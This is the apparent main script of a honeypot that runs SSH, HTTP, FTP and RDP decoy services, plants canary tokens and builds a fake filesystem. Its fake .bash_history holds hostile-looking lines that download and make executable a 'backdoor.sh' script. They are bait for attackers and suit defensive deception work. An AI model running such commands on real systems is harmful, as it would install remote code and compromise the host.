import threading
import yaml
import os
import sys
import signal
from datetime import datetime
from core.ssh_honeypot import start_ssh_honeypot
from core.http_honeypot import start_http_honeypot
from core.ftp_honeypot import start_ftp_honeypot
from core.rdp_honeypot import start_rdp_honeypot
from dashboard.dashboard import start_dashboard
from decoys.canary_tokens import generate_canary_file

# ─────────────────────────────────────────
# Load config
# ─────────────────────────────────────────
with open("config.yaml") as f:
    config = yaml.safe_load(f)

# ─────────────────────────────────────────
# Create required directories
# ─────────────────────────────────────────
os.makedirs("logs", exist_ok=True)
os.makedirs("decoys/fake_fs/home/admin", exist_ok=True)
os.makedirs("decoys/fake_fs/etc", exist_ok=True)
os.makedirs("decoys/fake_fs/var/log", exist_ok=True)

# ─────────────────────────────────────────
# Create fake filesystem files
# ─────────────────────────────────────────
def create_fake_filesystem():
    files = {
        "decoys/fake_fs/etc/passwd": (
            "root:x:0:0:root:/root:/bin/bash\n"
            "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
            "admin:x:1000:1000:Admin:/home/admin:/bin/bash\n"
            "deploy:x:1001:1001:Deploy Bot:/home/deploy:/bin/bash\n"
        ),
        "decoys/fake_fs/etc/shadow": (
            "root:$6$rounds=5000$fakehash$abc123xyz:18000:0:99999:7:::\n"
            "admin:$6$rounds=5000$fakehash$def456uvw:18000:0:99999:7:::\n"
            "deploy:$6$rounds=5000$fakehash$ghi789rst:18000:0:99999:7:::\n"
        ),
        "decoys/fake_fs/etc/hostname": "prod-server-01\n",
        "decoys/fake_fs/etc/hosts": (
            "127.0.0.1   localhost\n"
            "192.168.1.1 gateway\n"
            "192.168.1.100 prod-server-01\n"
        ),
        "decoys/fake_fs/var/log/auth.log": (
            f"Jun  1 12:00:01 prod-server-01 sshd[1234]: "
            f"Accepted password for admin from 192.168.1.50 port 54321 ssh2\n"
            f"Jun  1 12:05:00 prod-server-01 sshd[1235]: "
            f"Failed password for root from 10.0.0.1 port 22 ssh2\n"
        ),
        "decoys/fake_fs/home/admin/.bash_history": (
            "ls -la\n"
            "cd /var/www\n"
            "cat /home/admin/passwords.txt\n"
            "mysql -u root -p\n"
            "wget http://192.168.1.200/backdoor.sh\n"
            "chmod +x backdoor.sh\n"
            "sudo su\n"
        ),
    }
    for path, content in files.items():
        if not os.path.exists(path):
            with open(path, "w") as f:
                f.write(content)
    print("[*] Fake filesystem created.")

# ─────────────────────────────────────────
# Graceful shutdown
# ─────────────────────────────────────────
def shutdown(sig, frame):
    print("\n[!] Shutting down honeypot gracefully...")
    sys.exit(0)

signal.signal(signal.SIGINT, shutdown)
signal.signal(signal.SIGTERM, shutdown)

# ─────────────────────────────────────────
# Print startup banner
# ─────────────────────────────────────────
def print_banner():
    print("""
    ██╗  ██╗ ██████╗ ███╗   ██╗███████╗██╗   ██╗██████╗  ██████╗ ████████╗
    ██║  ██║██╔═══██╗████╗  ██║██╔════╝╚██╗ ██╔╝██╔══██╗██╔═══██╗╚══██╔══╝
    ███████║██║   ██║██╔██╗ ██║█████╗   ╚████╔╝ ██████╔╝██║   ██║   ██║   
    ██╔══██║██║   ██║██║╚██╗██║██╔══╝    ╚██╔╝  ██╔═══╝ ██║   ██║   ██║   
    ██║  ██║╚██████╔╝██║ ╚████║███████╗   ██║   ██║     ╚██████╔╝   ██║   
    ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝   ╚═╝   ╚═╝      ╚═════╝    ╚═╝   
    """)
    print(f"  Started at : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} UTC")
    print(f"  SSH        : port {config['honeypot']['ssh_port']}")
    print(f"  HTTP       : port {config['honeypot']['http_port']}")
    print(f"  FTP        : port {config['honeypot']['ftp_port']}")
    print(f"  RDP        : port {config['honeypot']['rdp_port']}")
    print(f"  Dashboard  : http://localhost:5050")
    print(f"  Logs       : logs/honeypot.log")
    print(f"  Events     : logs/events.jsonl")
    print("-" * 70)

# ─────────────────────────────────────────
# Main entry point
# ─────────────────────────────────────────
if __name__ == "__main__":

    print_banner()

    # Create fake filesystem decoys
    create_fake_filesystem()

    # Generate canary token file
    generate_canary_file(
        "decoys/fake_fs/home/admin/passwords.txt",
        f"http://YOUR_SERVER_IP:{config['honeypot']['http_port']}"
    )

    # Define all service threads
    threads = [
        threading.Thread(
            target=start_ssh_honeypot,
            args=(config["honeypot"]["ssh_port"],),
            name="SSH-Honeypot"
        ),
        threading.Thread(
            target=start_http_honeypot,
            args=(config["honeypot"]["http_port"],),
            name="HTTP-Honeypot"
        ),
        threading.Thread(
            target=start_ftp_honeypot,
            args=(config["honeypot"]["ftp_port"],),
            name="FTP-Honeypot"
        ),
        threading.Thread(
            target=start_rdp_honeypot,
            args=(config["honeypot"]["rdp_port"],),
            name="RDP-Honeypot"
        ),
        threading.Thread(
            target=start_dashboard,
            args=(5050,),
            name="Dashboard"
        ),
    ]

    # Start all threads
    for t in threads:
        t.daemon = True
        t.start()
        print(f"[+] Started {t.name}")

    print("\n[✓] All services running. Press Ctrl+C to stop.\n")

    # Keep main thread alive
    for t in threads:
        t.join()